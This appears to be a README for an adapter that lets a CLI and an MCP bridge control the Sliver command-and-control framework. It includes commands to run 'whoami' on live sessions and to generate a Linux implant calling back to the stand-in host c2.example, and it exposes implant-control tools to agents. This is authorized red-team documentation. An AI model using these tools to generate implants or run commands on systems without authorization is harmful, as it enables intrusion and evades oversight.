# SliverC2 adapter

Sliver is an open-source C2 framework (BishopFox). The kit adapter drives a local `sliver-client` via resource scripts and exposes it through the C2 adapter CLI and MCP bridge.

## Prerequisites

- Sliver server running on an authorized host; client config exported (`sliver-client` config or `~/.sliver-client/configs`).
- `sliver-client` available in the environment that runs the adapter (or in the MCP container image).
- The adapter config points to the client binary and optional config path.

## Adapter config (`c2/configs/sliver.example.json`)

```json
{
  "sliver": {
    "kind": "sliver",
    "client_bin": "sliver-client",
    "client_args": [],
    "config_path": "",
    "timeout_seconds": 60,
    "audit_log": "/workspace/c2-audit.jsonl"
  }
}
```

Environment placeholders are expanded, for example `"config_path": "${SLIVER_CLIENT_CONFIG}"`.

## Operations

```bash
python3 c2/c2_adapter.py --config c2-config.json --c2 sliver status
python3 c2/c2_adapter.py --config c2-config.json --c2 sliver sessions
python3 c2/c2_adapter.py --config c2-config.json --c2 sliver listeners
python3 c2/c2_adapter.py --config c2-config.json --c2 sliver execute --session <id> --command "whoami"
python3 c2/c2_adapter.py --config c2-config.json --c2 sliver generate --protocol mtls --host c2.example --port 8888 --os linux --arch amd64 --save /workspace/implant
```

The adapter writes a temporary Sliver resource script with the relevant console commands (`sessions`, `beacons`, `jobs`, `use <session>`, `execute`, `upload`, `download`, `generate`, `close`) and runs `sliver-client --rc <script>` (plus `--config <path>` when configured). Command output is returned as JSON and appended to the audit log.

## MCP bridge

Register the kit C2 MCP server (or expose the adapter inside a runner MCP container):

```json
{
  "name": "c2-adapters",
  "transport": "stdio",
  "command": "python3",
  "args": ["/opt/artex-c2/c2_mcp_server.py"],
  "env": {"ARTEX_C2_CONFIG": "/opt/artex-c2/c2-config.json"},
  "enabled": false,
  "timeout_seconds": 120
}
```

Tools: `c2_status`, `c2_sessions`, `c2_listeners`, `c2_execute`, `c2_upload`, `c2_download`, `c2_generate`, `c2_kill`.

## Notes

- Sliver console syntax can vary by version; adjust `command_map` in the adapter config if a command changed (the adapter supports per-action overrides).
- Prefer mTLS/WireGuard/HTTPS listeners with proper certificates and redirectors; never expose the teamserver publicly.
- Keep implant profiles and generated payload hashes in the audit record.
